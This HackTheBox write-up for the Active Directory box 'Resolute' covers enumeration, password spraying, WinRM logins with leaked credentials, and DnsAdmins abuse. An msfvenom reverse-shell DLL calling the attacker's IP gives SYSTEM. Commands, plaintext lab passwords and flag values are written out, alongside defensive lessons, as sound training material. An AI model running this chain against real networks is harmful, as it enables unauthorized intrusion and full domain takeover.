# 🏔️ Resolute — HackTheBox Writeup

> **Platform:** HackTheBox
> **Difficulty:** Medium
> **OS:** Windows Server 2016 — Active Directory Domain Controller
> **Author:** [Tanvir Ahmed](https://github.com/Tanvir-2) | [Portfolio](https://tanvirkarim.it)
> **Status:** ✅ Completed
> **Tags:** `Active Directory` `enum4linux` `Password Spraying` `WinRM` `PowerShell Transcripts` `DnsAdmins` `DLL Injection` `Privilege Escalation` `Domain Compromise`

---

## 📋 Table of Contents

1. [Lab Overview](#lab-overview)
2. [Reconnaissance](#reconnaissance)
3. [SMB / RPC Enumeration](#smb--rpc-enumeration)
4. [Password Spraying](#password-spraying)
5. [Initial Access](#initial-access)
6. [Privilege Escalation — Part 1: PowerShell Transcript Leak](#privilege-escalation--part-1-powershell-transcript-leak)
7. [Privilege Escalation — Part 2: DnsAdmins DLL Injection](#privilege-escalation--part-2-dnsadmins-dll-injection)
8. [Flags](#flags)
9. [Attack Chain](#-attack-chain)
10. [Skills Demonstrated](#-skills-demonstrated)
11. [Lessons Learned](#-lessons-learned)
12. [References](#references)
13. [Tools Used](#tools-used)

---

## 🏛️ Lab Overview

| Field | Details |
|-------|---------|
| **Target IP** | `10.129.96.155` |
| **Domain** | `megabank.local` |
| **OS** | Windows Server 2016 — Domain Controller |
| **Difficulty** | Medium |
| **Focus Areas** | AD enumeration, password spraying, credential leakage, DnsAdmins privilege escalation |

**Lab Summary:**
Resolute is a Windows Active Directory box. Anonymous enumeration with `enum4linux` exposes the full domain user list and a default password left in an account's description. Spraying that password across every user authenticates as **melanie**, granting a WinRM foothold. A forgotten **PowerShell transcript** leaks credentials for **ryan**, who belongs to the **DnsAdmins** group — abused to load a malicious DLL into the DNS service and execute code as **SYSTEM**.

---

## 🔍 Reconnaissance

### Port Scan

```bash
nmap -sC -sV -sS -A -T5 -p- -Pn 10.129.96.155
```

<img width="1124" height="586" alt="image" src="https://github.com/user-attachments/assets/cb6098bc-283e-48c0-8730-6c42b97b65bf" />


### Results

| Port | Service | Notes |
|------|---------|-------|
| 53/tcp | DNS | Microsoft DNS — later abused via DnsAdmins |
| 88/tcp | Kerberos | AD authentication |
| 135/tcp | msrpc | RPC endpoint mapper |
| 139/445/tcp | SMB | enum4linux / password spraying |
| 389/3268/tcp | LDAP | Active Directory — Domain: `megabank.local` |
| 5985/tcp | WinRM | Remote management (evil-winrm) |

**Confirmed:** the target is the **Domain Controller** for `megabank.local`.

---

## 🔗 SMB / RPC Enumeration

With SMB exposed, `enum4linux` was run to pull domain users, groups, and account metadata.

```bash
enum4linux -a 10.129.96.155
```

<img width="488" height="115" alt="image" src="https://github.com/user-attachments/assets/4622c260-847f-4804-a2e6-ad84ab29d31a" />
<img width="345" height="523" alt="image" src="https://github.com/user-attachments/assets/73d3968b-8e3d-4450-9302-69df5428d0b1" />



**Key findings:**
- A full list of domain users was recovered (melanie, ryan, marko, and many others).
- One account's **description field** leaked a default password:

```
Account created. Password set to Welcome123!
```

> **🎯 Critical Finding:** A password stored in an AD description field is world-readable to any authenticated (or, here, anonymously enumerable) user. It is rarely still valid on the account it mentions — but it is often reused elsewhere.

---

## 💥 Password Spraying

The leaked password `Welcome123!` was sprayed across the recovered user list over SMB. Spraying one password against many users avoids account lockout.

```bash
hydra -L newuser.txt -p 'Welcome123!' 10.129.96.155 smb
```

<img width="1405" height="257" alt="image" src="https://github.com/user-attachments/assets/b0273232-6201-4206-828a-1c59937cb576" />


**Valid credentials recovered:**

```
melanie : Welcome123!
```

> The password belonged to a different account's note but was still active for **melanie** — a classic password-reuse win.

---

## 🚪 Initial Access

The credentials were replayed over WinRM for an interactive shell.

```bash
evil-winrm -i 10.129.96.155 -u melanie -p 'Welcome123!'
```

<img width="1221" height="251" alt="image" src="https://github.com/user-attachments/assets/f66e1a96-591d-4cf9-aa99-4ff6a6ae9aaf" />


### User Flag

```powershell
C:\Users\melanie\Desktop> type user.txt
```

<img width="584" height="236" alt="image" src="https://github.com/user-attachments/assets/7bdb98f7-181e-4b9b-b15c-ebe88fd00b15" />


```
user.txt: 48d5cbdc81ac016770187c1c052fc3b7
```

> **Note:** the `user.txt` value was in an image in the source notes — drop the exact string from your own screenshot here before publishing.

---

## 🔺 Privilege Escalation — Part 1: PowerShell Transcript Leak

Enumerating the filesystem revealed a hidden `PSTranscripts` directory. PowerShell transcription logs every command — and sometimes credentials typed on the command line.

```powershell
C:\> cd C:\PSTranscripts
# -> date-named subdirectory -> PowerShell_transcript.*.txt
```

<img width="709" height="294" alt="image" src="https://github.com/user-attachments/assets/3c512a7c-d8c3-47d0-9b56-4e562775988d" />


Reading the transcript line by line revealed a command where another user's credentials were passed in cleartext:

```
ryan : Serv3r4Admin4cc123!
```

<img width="1032" height="417" alt="image" src="https://github.com/user-attachments/assets/87996695-d109-4f3a-8c73-6345b4d8f10a" />
<img width="1082" height="126" alt="image" src="https://github.com/user-attachments/assets/af9e5408-7a36-486c-b4fc-e1233f14c6b8" />
<img width="1106" height="221" alt="image" src="https://github.com/user-attachments/assets/98e031dc-f56f-4ba7-a10b-836b5c7af805" />



The credentials were replayed over WinRM to pivot to **ryan**:

```bash
evil-winrm -i 10.129.96.155 -u ryan -p 'Serv3r4Admin4cc123!'
```

<img width="1136" height="238" alt="image" src="https://github.com/user-attachments/assets/018b4a64-dc06-43b6-96fc-758a341b9048" />


> **🎯 Finding:** PowerShell transcripts and logs frequently capture secrets passed as command-line arguments. They are a prime post-foothold hunting ground.

---

## 🔺 Privilege Escalation — Part 2: DnsAdmins DLL Injection

Checking ryan's group memberships showed membership of the **DnsAdmins** group. Members of DnsAdmins can specify a `ServerLevelPluginDll` for the DNS service — and because the DNS service runs as **SYSTEM**, that DLL is loaded and executed with full privileges.

```powershell
whoami /groups    # -> MEGABANK\DnsAdmins
```

### Step 1 — Craft a Malicious DLL

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.16.8 LPORT=4444 -f dll > exp.dll
```

<img width="808" height="582" alt="image" src="https://github.com/user-attachments/assets/7cd94af2-50b1-468b-aad4-4d4ced7e43a3" />


### Step 2 — Serve the DLL & Start a Listener

```bash
# host the DLL over SMB (or a share) reachable by the DC
nc -lvnp 4444
```

### Step 3 — Register the DLL with the DNS Service

As a DnsAdmin, point the DNS server at the attacker-hosted DLL and restart the service:

```powershell
dnscmd.exe /config /serverlevelplugindll \\10.10.16.8\home\exp.dll

# restart the DNS service to load the plugin DLL
sc.exe stop dns
sc.exe start dns
```

<img width="1684" height="448" alt="image" src="https://github.com/user-attachments/assets/662c50b9-6e32-462a-82b2-e8ce8fcf02b5" />


### SYSTEM Shell Received

<img width="566" height="266" alt="image" src="https://github.com/user-attachments/assets/8760606e-ddd9-4826-955a-38cce235d246" />


```
connect to [10.10.16.8] from (UNKNOWN) [10.129.96.155]
C:\Windows\system32> whoami
nt authority\system
```

> **🏆 Full domain compromise** — code execution as SYSTEM on the Domain Controller.

---

## 🚩 Flags

```powershell
C:\Users\Administrator\Desktop> type root.txt
```

<img width="701" height="272" alt="image" src="https://github.com/user-attachments/assets/19fa4c55-e0ae-46f0-9405-44e6e2f7b58f" />


| Flag | Location | Value |
|------|----------|-------|
| **user.txt** | `C:\Users\melanie\Desktop\user.txt` | *(48d5cbdc81ac016770187c1c052fc3b7)* |
| **root.txt** | `C:\Users\Administrator\Desktop\root.txt` | *(4dc83bb2a6ff2bee5656c4c7c7c6fe6c)* |

> **Note:** both flag values were embedded as images in the source notes — fill them in from your own captures before publishing.

---

## 🗺️ Attack Chain

```
┌─────────────────────────────────────────────────────────────────────────┐
│                       RESOLUTE — ATTACK CHAIN                          │
└─────────────────────────────────────────────────────────────────────────┘

[Attacker 10.10.16.8]
        │
        │ 1. Nmap → DC for megabank.local (DNS, Kerberos, LDAP, SMB, WinRM)
        ▼
[SMB / RPC Enumeration]
        │
        │ 2. enum4linux -a → full user list
        │ 3. account description leaks default password: Welcome123!
        ▼
[Password Spraying]
        │
        │ 4. hydra -L users -p Welcome123! smb → melanie : Welcome123!
        ▼
[Initial Access — melanie]
        │
        │ 5. evil-winrm as melanie
        │ 6. user.txt
        ▼
[Privesc 1 — PowerShell transcript]
        │
        │ 7. C:\PSTranscripts\<date>\PowerShell_transcript.*.txt
        │ 8. leaks ryan : Serv3r4Admin4cc123!
        │ 9. evil-winrm as ryan
        ▼
[Privesc 2 — DnsAdmins DLL injection]
        │
        │ 10. whoami /groups → MEGABANK\DnsAdmins  ⭐
        │ 11. msfvenom → exp.dll (x64 reverse shell)
        │ 12. dnscmd /config /serverlevelplugindll \\attacker\...\exp.dll
        │ 13. restart DNS service (runs as SYSTEM) → loads DLL
        ▼
[SYSTEM on the Domain Controller]
        │
        │ 14. root.txt
        ▼
[🏆 DOMAIN PWNED]
```

---

## 🛡️ Skills Demonstrated

| # | Skill | MITRE ATT&CK Technique | TTP ID |
|---|-------|------------------------|--------|
| 1 | Port scanning & DC identification | Network Service Discovery | T1046 |
| 2 | SMB/AD enumeration (enum4linux) | Account Discovery: Domain Account | T1087.002 |
| 3 | Credential harvesting from AD descriptions | Unsecured Credentials | T1552 |
| 4 | Password spraying | Brute Force: Password Spraying | T1110.003 |
| 5 | WinRM remote access | Remote Services: Windows Remote Management | T1021.006 |
| 6 | Credentials in PowerShell transcripts | Unsecured Credentials: Credentials in Files | T1552.001 |
| 7 | Lateral movement via reused creds | Valid Accounts: Domain Accounts | T1078.002 |
| 8 | Group membership enumeration | Permission Groups Discovery | T1069.002 |
| 9 | DnsAdmins DLL injection → SYSTEM | Event Triggered Execution / Abuse Elevation | T1546 |
| 10 | Malicious DLL generation (msfvenom) | Command and Scripting Interpreter | T1059 |

---

## 📚 Lessons Learned

### 🔴 Offensive Perspective

1. **Always read AD description fields.** `enum4linux` surfaced a default password sitting in a description. These notes are a recurring source of initial credentials.

2. **Spray, don't brute-force.** One password against the whole user list found a valid account without risking lockout. Password reuse means a leaked credential rarely stays confined to one account.

3. **Hunt PowerShell transcripts after a foothold.** `C:\PSTranscripts` (and PowerShell history / event logs) regularly capture credentials typed on the command line. This single file leaked the pivot to ryan.

4. **Check every group membership.** `DnsAdmins` looks harmless but grants SYSTEM on a DC via `ServerLevelPluginDll`. `whoami /groups` at every hop is mandatory — "boring" groups are often the escalation.

5. **DnsAdmins = Domain Admin equivalent on a DC.** The DNS service runs as SYSTEM, so loading an arbitrary plugin DLL is effectively full compromise.

### 🔵 Defensive Perspective

1. **Never store passwords in AD attributes.** Description, info, and comment fields are readable by any authenticated user. Audit them and remove secrets.

2. **Disable null/anonymous SMB enumeration.** Restrict `RestrictAnonymous` so the domain user list cannot be pulled by unauthenticated attackers.

3. **Secure PowerShell logging.** Transcription is valuable for defenders, but transcripts must be stored with tight ACLs so low-privilege users cannot read other users' captured commands.

4. **Tightly control DnsAdmins membership.** Treat it as a Tier-0 / Domain-Admin-equivalent group. Audit membership, and monitor for `dnscmd /config /serverlevelplugindll` and unexpected DNS service restarts.

5. **Enforce strong, unique passwords and lockout policies.** `Welcome123!` is a trivially sprayable default; rotation and complexity policy would have closed the entry point.

### 🟡 Key Takeaways

- **Descriptions → spray → reuse** is a canonical AD initial-access chain.
- **Post-exploitation hunting wins boxes** — the pivot to ryan came from a log file, not an exploit.
- **"Low-impact" groups can be Tier-0** — DnsAdmins grants SYSTEM on a DC.
- **Credentials leak into logs** — transcripts, histories, and event logs are all fair game.

---

## 📎 References

| Resource | URL |
|----------|-----|
| HackTheBox — Resolute | https://www.hackthebox.com/ |
| DnsAdmins to SYSTEM (ired.team) | https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/from-dnsadmins-to-system-to-domain-compromise |
| Evil-WinRM | https://github.com/Hackplayers/evil-winrm |
| MITRE ATT&CK — Password Spraying | https://attack.mitre.org/techniques/T1110/003/ |
| MITRE ATT&CK — Unsecured Credentials | https://attack.mitre.org/techniques/T1552/ |
| MITRE ATT&CK — Event Triggered Execution | https://attack.mitre.org/techniques/T1546/ |

---

## 🧰 Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and DC identification |
| `enum4linux` | SMB/AD user and metadata enumeration |
| `hydra` | SMB password spraying |
| `evil-winrm` | WinRM shells as melanie and ryan |
| `msfvenom` | Malicious x64 reverse-shell DLL |
| `dnscmd.exe` | Registering the plugin DLL (DnsAdmins abuse) |
| `nc` (netcat) | Reverse-shell listener |

---

<div align="center">

**[⬅ Back to Portfolio](https://github.com/Tanvir-2) | [🌐 tanvirkarim.it](https://tanvirkarim.it)**

*Resolute — HackTheBox | Medium | AD: Password Spray → Transcript Leak → DnsAdmins → SYSTEM*

</div>
